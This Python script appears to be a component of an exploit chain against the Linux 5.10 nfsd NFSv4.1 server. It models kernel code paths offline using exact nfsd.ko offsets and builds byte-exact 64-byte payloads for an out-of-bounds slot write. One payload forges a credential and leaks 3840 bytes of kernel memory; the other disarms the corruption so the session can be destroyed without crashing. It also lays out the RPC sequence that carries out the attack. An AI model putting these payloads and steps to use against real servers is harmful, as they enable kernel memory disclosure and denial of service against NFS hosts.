#!/usr/bin/env python3
"""destroy_claude.py -- is the nfsd4.1 "leak victim" session destroyable, and
with exactly which 64-byte tag?

Offline only: no socket, no VM.  Everything below is a *model* of the
5.10.0-46 nfsd code paths, with the offsets taken from DWARF
(nfsd.ko debug info) and cross-checked against experiments/free_chain.py.

    python3 experiments/destroy_claude.py            # report
    python3 experiments/destroy_claude.py --selftest # assertions only

Paths modelled (nfsd.ko offsets, see OFFSETS below):

  DESTROY:  nfsd4_destroy_session   +0x35b20
              nfsd4_mach_creds_match +0x34590   (called at +0x35be3)
              mark_session_dead_locked inline    (+0x35bf0 .. +0x35c07)
              nfsd4_put_session_locked +0x322c0  (called at +0x35cd2)
                nfsd4_del_conns          +0x301c0
                nfsd4_put_drc_mem inline
                free_session_slots inline +0x32341 .. +0x323d5
  SEQUENCE replay cred check:  same_creds +0x2dd80 (inlined groups_equal
              at +0x2ddb4), replay_matches_cache (nfs4state.c:3929)
  Cache store:  nfsd4_store_cache_entry inlined in nfsd4_sequence_done
              +0x36460 .. +0x36618 (free_svc_cred at +0x3650b)

What the model proves (and what it cannot):
  * DESTROY never calls same_creds() -> a uid "mismatch" cannot short
    circuit anything on the destroy path; the only cred-sensitive call is
    nfsd4_mach_creds_match(), a no-op unless cl_mach_cred (SP4_MACH_CRED).
  * free_svc_cred() writes through cr_group_info: 'lock decl (%rax)' at
    +0x323c7, guarded only by 'test rax,rax; je' (+0x323c2/+0x323c5).
    group_info == 0xfffffe0000000008 (RO IDT page) => supervisor write
    to a read-only page with nn->client_lock held.
"""
import struct
import sys

try:
    import free_chain as fc                      # constants cross-check only
except Exception:                                # pragma: no cover
    fc = None

# --------------------------------------------------------------------------
# Types (DWARF, nfsd.ko 5.10.0-46-cloud-amd64)
# --------------------------------------------------------------------------
SL_SEQID, SL_STATUS, SL_CRED = 0x00, 0x04, 0x08
SL_DATALEN, SL_OPCNT, SL_FLAGS, SL_DATA = 0x40, 0x44, 0x46, 0x47
SLOT_SIZE = 72

CR_UID, CR_GID, CR_GROUP_INFO = 0x00, 0x04, 0x08
CR_FLAVOR, CR_RAW_PRIN, CR_PRIN, CR_TARG, CR_GSS = 0x10, 0x18, 0x20, 0x28, 0x30
SVC_CRED_SIZE = 56

SE_REF, SE_FLAGS, SE_CLIENT, SE_CONNS, SE_SLOTS = 0x00, 0x28, 0x30, 0x98, 0xB0
CL_MACH_CRED = 0x138

# tag byte i is copied to <slot> + 7 + i  (OOB_PAYLOAD_BIAS, measured)
OOB_BIAS = 7
TAG_CRED = SL_CRED - OOB_BIAS            # 1
TAG_DATALEN = SL_DATALEN - OOB_BIAS      # 57
TAG_OPCNT = SL_OPCNT - OOB_BIAS          # 61
TAG_FLAGS = SL_FLAGS - OOB_BIAS          # 63
TAGLEN = 64

NFSD4_SLOT_INUSE = 0x01
NFSD4_SLOT_CACHETHIS = 0x02
NFSD4_SLOT_INITIALIZED = 0x04
NFSD4_SLOT_CACHED = 0x08
NFS4_SESSION_DEAD = 0x10

RO_IDT_PAGE = 0xFFFFFE0000000000
GROUP_INFO = RO_IDT_PAGE + 8             # the "readable, unwritable" pointer
LEAK_DATALEN = 3840

# nfsd.ko offsets (build 5.10.0-46-cloud-amd64)
OFF = dict(destroy_session=0x35b20, mach_creds=0x34590, put_session=0x322c0,
           del_conns=0x301c0, free_slots=0x32341, free_slots_gi_test=0x323c2,
           free_slots_lockdecl=0x323c7, free_slots_groups_free=0x323d1,
           free_slots_kfree_slot=0x323a9, same_creds=0x2dd80,
           groups_equal=0x2ddb4, seq_done=0x36460, seq=0x35d60,
           check_slot_seqid=0x4020)

# --------------------------------------------------------------------------
# svc_cred values.  AUTH_NULL = {uid=INVALID_UID, gid=INVALID_GID,
# group_info=groups_alloc(0) (kmalloc-8, ngroups 0), flavor=0}
# (svcauth_unix.c:750 svcauth_null_accept).
# --------------------------------------------------------------------------
def cred(uid=0, gid=0, gi=0, flavor=0, raw=0, prin=0, targ=0, gss=0):
    return dict(uid=uid & 0xFFFFFFFF, gid=gid & 0xFFFFFFFF, gi=gi,
                flavor=flavor & 0xFFFFFFFF, raw=raw, prin=prin,
                targ=targ, gss=gss)


AUTH_NULL_CRED = cred(uid=0xFFFFFFFF, gid=0xFFFFFFFF, gi=0xFFFF888000001000,
                      flavor=0)
AUTH_UNIX0_CRED = cred(uid=0, gid=0, gi=0xFFFF888000002000, flavor=1)


def leak_cred():
    """cred after corrupt_tag(LEAK_DATALEN): uid/gid -1, gi = RO IDT page."""
    return cred(uid=0xFFFFFFFF, gid=0xFFFFFFFF, gi=GROUP_INFO, flavor=0)


def freechain_cred(principal=0):
    """free_chain.forge_cred_tag(): everything zero, only cr_principal set."""
    return cred(0, 0, 0, 0, 0, principal, 0, 0)


def safe_cred(principal=0):
    """Destroy-safe *and* replay-proof: gi=0 (free path ok), gss flavor +
    uid/gid 0xFFFFFFFE so no AUTH_NULL/AUTH_UNIX request can ever match it
    and reach groups_equal() with a NULL group_info."""
    return cred(uid=0xFFFFFFFE, gid=0xFFFFFFFE, gi=0, flavor=9,
                raw=0, prin=principal, targ=0, gss=0)


# --------------------------------------------------------------------------
# tag builders (64 bytes; tag[i] -> slot + 7 + i)
# --------------------------------------------------------------------------
def tag_from_cred(c, datalen=0, opcnt=1, flags=0):
    t = bytearray(TAGLEN)
    struct.pack_into("<I", t, TAG_CRED + CR_UID, c['uid'])
    struct.pack_into("<I", t, TAG_CRED + CR_GID, c['gid'])
    struct.pack_into("<Q", t, TAG_CRED + CR_GROUP_INFO, c['gi'])
    struct.pack_into("<I", t, TAG_CRED + CR_FLAVOR, c['flavor'])
    struct.pack_into("<Q", t, TAG_CRED + CR_RAW_PRIN, c['raw'])
    struct.pack_into("<Q", t, TAG_CRED + CR_PRIN, c['prin'])
    struct.pack_into("<Q", t, TAG_CRED + CR_TARG, c['targ'])
    struct.pack_into("<Q", t, TAG_CRED + CR_GSS, c['gss'])
    struct.pack_into("<I", t, TAG_DATALEN, datalen)
    struct.pack_into("<H", t, TAG_OPCNT, opcnt)
    t[TAG_FLAGS] = flags
    return bytes(t)


def leak_tag(datalen=LEAK_DATALEN):
    return tag_from_cred(leak_cred(), datalen, 1,
                         NFSD4_SLOT_CACHETHIS | NFSD4_SLOT_INITIALIZED |
                         NFSD4_SLOT_CACHED)


def disarm_tag(principal=0):
    return tag_from_cred(safe_cred(principal), 0, 1,
                         NFSD4_SLOT_CACHETHIS | NFSD4_SLOT_INITIALIZED |
                         NFSD4_SLOT_CACHED)


def slot_view(tag):
    """What the 64 tag bytes leave in the neighbouring slot record."""
    s = bytearray(SLOT_SIZE)
    for i, b in enumerate(tag):
        if OOB_BIAS + i < SLOT_SIZE:
            s[OOB_BIAS + i] = b
    return bytes(s)


# --------------------------------------------------------------------------
# model: free_svc_cred / free_session_slots  (nfsd.ko+0x32341 .. +0x323d5)
# --------------------------------------------------------------------------
def is_canonical_kernel(p):
    return 0xFFFF800000000000 <= p <= 0xFFFFFFFFFFFFFFFF


def free_svc_cred(c, events):
    """Mirror of free_session_slots' inlined free_svc_cred."""
    if c['gi']:                       # test rax,rax ; je  -> skipped when 0
        events.append(("write", c['gi'], 4, "lock decl (group_info->usage)"))
        if c['gi'] & 0xFFF == 8 and RO_IDT_PAGE <= c['gi'] < RO_IDT_PAGE + 0x1000:
            events.append(("fault", 3, 0, "supervisor write to RO IDT page"))
        # atomic_dec_and_test == 0 -> groups_free(gi)
    for name in ("raw", "prin", "targ"):
        if c[name]:
            if not is_canonical_kernel(c[name]):
                events.append(("fault", 0, 0, "kfree(non-canonical %s)" % name))
            else:
                events.append(("kfree", c[name], 0, name))
    if c['gss']:
        events.append(("gss_mech_put", c['gss'], 0, "gss"))


def free_session_slots(creds):
    ev = []
    for c in creds:
        free_svc_cred(c, ev)
    ev.append(("kfree", id(creds), 0, "kfree(slot) x%d" % len(creds)))
    return ev


def classify(ev):
    bad = [e for e in ev if e[0] == "fault"]
    if bad:
        return "FATAL: " + bad[0][3]
    return "safe"


# --------------------------------------------------------------------------
# model: same_creds  (nfsd.ko+0x2dd80)
#   is_gss_cred(cr1) != is_gss_cred(cr2)  -> false
#   cr_uid  -> false ; cr_gid -> false ; groups_equal (deref g1->ngroups,
#   then g2->ngroups) ; cr_principal pointer/strcmp.
# Any NULL/low group_info pointer faults at +0x4 (movslq 0x4(%r8) / cmp
# 0x4(%rcx)).
# --------------------------------------------------------------------------
def same_creds(cr1, cr2):
    trace = []

    def gss(c):
        return c['flavor'] > 8          # RPC_AUTH_MAXFLAVOR == 8

    if gss(cr1) != gss(cr2):
        trace.append("flavor class differs -> false (no group_info deref)")
        return False, trace
    if cr1['uid'] != cr2['uid']:
        trace.append("cr_uid %#x != %#x -> false (no group_info deref)"
                     % (cr1['uid'], cr2['uid']))
        return False, trace
    if cr1['gid'] != cr2['gid']:
        trace.append("cr_gid differs -> false (no group_info deref)")
        return False, trace
    for c in (cr1, cr2):
        if not is_canonical_kernel(c['gi']):
            trace.append("groups_equal derefs group_info=%#x -> FAULT at %#x"
                         % (c['gi'], (c['gi'] or 0) + 4))
            return None, trace
    trace.append("groups_equal(%#x, %#x) -> ngroups compare (read-only)"
                 % (cr1['gi'], cr2['gi']))
    if cr1['prin'] != cr2['prin']:
        if not cr1['prin'] or not cr2['prin']:
            trace.append("cr_principal one NULL -> false")
            return False, trace
        trace.append("strcmp(cr_principal)")
        return cr1['prin'] == cr2['prin'], trace
    trace.append("cr_principal pointers equal -> true")
    return True, trace


# --------------------------------------------------------------------------
# model: nfsd4_destroy_session
# --------------------------------------------------------------------------
def destroy_session(clp_mach_cred, se_ref, se_flags, ref_held_by_me,
                    rq_cred, cl_cred):
    """Return (status_name, note).  Mirrors nfsd.ko+0x35b20 .. +0x35cd2."""
    if not nfsd4_mach_creds_match(clp_mach_cred, cl_cred, rq_cred):
        return "nfserr_wrong_cred", "put_session on the way out (no free)"
    # find_in_sessionid_hashtbl() already did atomic_inc(&se_ref)
    if is_session_dead(se_flags):
        return "nfserr_badsession", "unhashed already"
    need = 1 + ref_held_by_me
    if se_ref > need:                        # cmp %edx,%eax ; jl
        return "nfserr_jukebox", "se_ref %d > %d, session kept" % (se_ref, need)
    se_flags |= NFS4_SESSION_DEAD
    # unhash_session(), nfsd4_probe_callback_sync()
    se_ref -= 1
    if se_ref == 0 and is_session_dead(se_flags):
        return "nfserr_ok", "free_session() -> del_conns + free_session_slots"
    return "nfserr_ok", "not freed (se_ref=%d)" % se_ref


def is_session_dead(flags):
    return bool(flags & NFS4_SESSION_DEAD)


def nfsd4_mach_creds_match(clp_mach_cred, cl_cred, rq_cred):
    if not clp_mach_cred:                   # cmpb $0,0x138(%rdi) ; je true
        return True
    return (cl_cred['gss'] == rq_cred['gss'] and
            cl_cred['prin'] == rq_cred['prin'])


# --------------------------------------------------------------------------
# report
# --------------------------------------------------------------------------
def report():
    print("== 1. DESTROY path, credential comparisons ==")
    print("same_creds() is called from: replay_matches_cache (nfsd.ko"
          "+0x%x via nfsd4_sequence +0x%x), nfsd4_setclientid*, "
          "nfsd4_exchange_id." % (OFF['same_creds'], OFF['seq']))
    print("nfsd4_destroy_session (+0x%x) calls ONLY nfsd4_mach_creds_match"
          " (+0x%x, call site +0x35be3)." % (OFF['destroy_session'],
                                             OFF['mach_creds']))
    for mach in (False, True):
        st, note = destroy_session(mach, 1, 0, 0, AUTH_NULL_CRED, leak_cred())
        print("  cl_mach_cred=%-5s -> %-18s %s" % (mach, st, note))
    print("  -> with SP4_NONE (AUTH_NULL/AUTH_UNIX) there is NO cred compare"
          " at all; sl_cred is never read by DESTROY.")

    print("\n== 2. refcount gate ==")
    for se_ref, held in ((1, 0), (2, 0), (2, 1), (1, 1)):
        st, note = destroy_session(False, se_ref, 0, held, AUTH_NULL_CRED,
                                   leak_cred())
        print("  se_ref=%d ref_held_by_me=%d -> %-16s %s"
              % (se_ref, held, st, note))

    print("\n== 3. free_session_slots -> free_svc_cred (nfsd.ko+0x%x) =="
          % OFF['free_slots'])
    cases = [("real AUTH_UNIX cred", cred(0, 0, 0xFFFF888000002000, 1)),
             ("leak forge (gi=IDT)", leak_cred()),
             ("free_chain forge", freechain_cred()),
             ("disarm forge", safe_cred())]
    for name, c in cases:
        ev = free_session_slots([c])
        print("  %-22s -> %s" % (name, classify(ev)))
        if name.startswith("leak"):
            print("      events: %s" % [e[0] + "@%#x" % e[1] if e[1] else e[0]
                                        for e in ev if e[0] != "kfree"])

    print("\n== 4. replay: same_creds(rq_cred, slot->sl_cred)"
          " (nfsd.ko+0x%x) ==" % OFF['same_creds'])
    for rqn, rq in (("AUTH_NULL", AUTH_NULL_CRED),
                    ("AUTH_UNIX(0)", AUTH_UNIX0_CRED)):
        for sn, sc in (("leak forge", leak_cred()),
                       ("free_chain forge", freechain_cred()),
                       ("disarm forge", safe_cred())):
            ok, tr = same_creds(rq, sc)
            print("  %-13s vs %-17s -> %-6s %s"
                  % (rqn, sn, {True: "TRUE", False: "false", None: "FAULT"}[ok],
                     tr[-1]))

    print("\n== 5. the exact destroy-safe tag (64 bytes) ==")
    t = disarm_tag()
    print("  (tag byte i lands at slot+%d+i; slot = the neighbour of the"
          " SEQUENCE slot)" % OOB_BIAS)
    for off, nm, fmt, sz in ((TAG_CRED + CR_UID, "cr_uid", "<I", 4),
                             (TAG_CRED + CR_GID, "cr_gid", "<I", 4),
                             (TAG_CRED + CR_GROUP_INFO, "cr_group_info", "<Q", 8),
                             (TAG_CRED + CR_FLAVOR, "cr_flavor", "<I", 4),
                             (TAG_CRED + CR_RAW_PRIN, "cr_raw_principal", "<Q", 8),
                             (TAG_CRED + CR_PRIN, "cr_principal", "<Q", 8),
                             (TAG_CRED + CR_TARG, "cr_targ_princ", "<Q", 8),
                             (TAG_CRED + CR_GSS, "cr_gss_mech", "<Q", 8),
                             (TAG_DATALEN, "sl_datalen", "<I", 4),
                             (TAG_OPCNT, "sl_opcnt", "<H", 2)):
        v = struct.unpack_from(fmt, t, off)[0]
        print("  tag[%2d..%2d] = %-18s = %#x   (slot+0x%x)"
              % (off, off + sz - 1, nm, v, off + OOB_BIAS))
    print("  tag[63]          = sl_flags           = 0x%02x   (slot+0x%x)"
          % (t[TAG_FLAGS], TAG_FLAGS + OOB_BIAS))
    print("  tag[0]           = sl_status[23:16]  = 0x%02x" % t[0])
    print("  hex: %s" % t.hex())

    print("\n== 6. RPC sequence ==")
    for line in ("1. EXCHANGE_ID (AUTH_NULL, SP4_NONE) -> clid",
                 "2. CREATE_SESSION(clid, fchan cached=100/slots=84) -> carrier"
                 "  + prime SEQUENCE",
                 "3. CREATE_SESSION -> leak victim V (same shape)",
                 "4. for each j0: SEQUENCE(V, seqid=sl_seqid+1, cachethis=1)"
                 " with tag=leak_tag(3840)  [writes the neighbour slot]",
                 "5. probe every slot: SEQUENCE(V, seqid=stored, cachethis=1)"
                 " -> 3840-byte blob identifies the corrupted slot k",
                 "6. DISARM: SEQUENCE(V, seqid=sl_seqid(j0)+1, cachethis=1) with"
                 " tag=disarm_tag()  -- same j0 as step 4, same 64-byte length",
                 "7. VERIFY: re-probe slot k with its stored seqid -> the 3840"
                 " byte reply is gone  ==  the disarm hit k",
                 "8. DESTROY_SESSION(V) inside a compound whose SEQUENCE is the"
                 " carrier: [SEQUENCE(carrier), DESTROY(V), OPEN x N]",
                 "   (never use V's own sessionid as the compound session:"
                 " nfsd4_last_compound_op would reject a non-final DESTROY)"):
        print("   " + line)

    print("\n== 7. kcore assertions for the lab (do NOT run here) ==")
    for line in ("A1 session V in sessionid_hashtbl: all 84 se_slots[i] readable",
                 "A2 for every slot i: *(u64*)(slot+0x10) == 0        (gi)",
                 "A3 for every slot i: *(u64*)(slot+0x20)==*(u64*)(slot+0x28)=="
                 "*(u64*)(slot+0x30)==*(u64*)(slot+0x38)==0",
                 "A4 slot k: *(u32*)(slot+0x40) == 0   (sl_datalen, was 3840)",
                 "A5 atomic_read(se_ref) == 0 and !(se_flags & 0x10) before"
                 " DESTROY",
                 "A6 after DESTROY: sessionid no longer hashed, se_conns empty,"
                 " no oops in dmesg/PF at 0xfffffe0000000008",
                 "A7 (negative control) DESTROY with gi=0xfffffe0000000008"
                 " -> #PF err 0x0003 in free_session_slots +0x323c7"):
        print("   " + line)


def selftest():
    fails = []

    def ck(cond, msg):
        if not cond:
            fails.append(msg)

    if fc is not None:
        ck(fc.TAG_CRED == TAG_CRED, "TAG_CRED matches free_chain")
        ck(fc.TAG_DATALEN == TAG_DATALEN, "TAG_DATALEN matches free_chain")
        ck(fc.TAG_OPCNT == TAG_OPCNT, "TAG_OPCNT matches free_chain")
        ck(fc.TAG_FLAGS == TAG_FLAGS, "TAG_FLAGS matches free_chain")
        ck(fc.SL_CRED_OFF == SL_CRED and fc.SL_DATALEN_OFF == SL_DATALEN,
           "slot offsets match free_chain")
        ck(fc.forge_cred_tag(0)[fc.TAG_DATALEN:fc.TAG_DATALEN + 4] == b"\0" * 4,
           "free_chain tag has sl_datalen 0")
    ck(len(disarm_tag()) == TAGLEN, "disarm tag is 64 bytes")
    ck(disarm_tag()[TAG_CRED + CR_GROUP_INFO:TAG_CRED + CR_GROUP_INFO + 8]
       == b"\0" * 8, "disarm tag: cr_group_info == 0 (free path rule)")
    ck(disarm_tag()[TAG_CRED + CR_UID:TAG_CRED + CR_UID + 4]
       == b"\xfe\xff\xff\xff", "disarm tag: cr_uid != any AUTH_NULL/UNIX uid")
    ck(disarm_tag()[TAG_FLAGS] == 0x0E, "disarm tag: flags CACHETHIS|INIT|CACHED")
    sv = slot_view(disarm_tag())
    ck(struct.unpack_from("<Q", sv, SL_CRED + CR_GROUP_INFO)[0] == 0,
       "slot view: gi at slot+0x10 == 0")
    ck(struct.unpack_from("<I", sv, SL_DATALEN)[0] == 0, "slot view: datalen 0")
    ck(struct.unpack_from("<I", sv, SL_CRED + CR_FLAVOR)[0] == 9,
       "slot view: gss flavor")
    lv = slot_view(leak_tag())
    ck(struct.unpack_from("<Q", lv, SL_CRED + CR_GROUP_INFO)[0] == GROUP_INFO,
       "slot view: leak tag plants GROUP_INFO")
    ck(struct.unpack_from("<I", lv, SL_DATALEN)[0] == LEAK_DATALEN,
       "slot view: leak tag plants sl_datalen")

    ck(classify(free_session_slots([leak_cred()])).startswith("FATAL"),
       "leak cred kills the free path")
    ck(classify(free_session_slots([freechain_cred()])) == "safe",
       "free_chain cred is free-safe")
    ck(classify(free_session_slots([safe_cred()])) == "safe",
       "disarm cred is free-safe")
    ck(classify(free_session_slots([freechain_cred(0x9999999999999999)]))
       .startswith("FATAL"), "non-canonical cr_principal is rejected")

    ok, _ = same_creds(AUTH_NULL_CRED, leak_cred())
    ck(ok is not None, "leak cred replay does not fault")
    ok, _ = same_creds(AUTH_UNIX0_CRED, freechain_cred())
    ck(ok is None, "free_chain cred + AUTH_UNIX(uid 0) would NULL-deref")
    for rq in (AUTH_NULL_CRED, AUTH_UNIX0_CRED):
        ok, tr = same_creds(rq, safe_cred())
        ck(ok is False and "fault" not in " ".join(tr).lower(),
           "disarm cred is never replayed")
        ck("no group_info deref" in tr[-1], "disarm cred short-circuits early")

    st, _ = destroy_session(False, 1, 0, 0, AUTH_NULL_CRED, leak_cred())
    ck(st == "nfserr_ok", "idle session destroy reaches free_session")
    st, _ = destroy_session(False, 2, 0, 0, AUTH_NULL_CRED, leak_cred())
    ck(st == "nfserr_jukebox", "busy session -> jukebox")
    gss_cl = cred(0, 0, 0xFFFF888000003000, 6, gss=0xFFFFA00000001000,
                  prin=0xFFFF888000004000)
    st, _ = destroy_session(True, 1, 0, 0, AUTH_NULL_CRED, gss_cl)
    ck(st == "nfserr_wrong_cred", "SP4_MACH_CRED client without gss -> wrong_cred")
    st, _ = destroy_session(False, 1, 0, 0, AUTH_NULL_CRED, gss_cl)
    ck(st == "nfserr_ok", "non-MACH client ignores cl_cred differences")

    print("[selftest] %d failure(s)" % len(fails))
    for f in fails:
        print("  FAIL " + f)
    return 0 if not fails else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    selftest()
    print()
    report()
    return 0


if __name__ == "__main__":
    sys.exit(main())
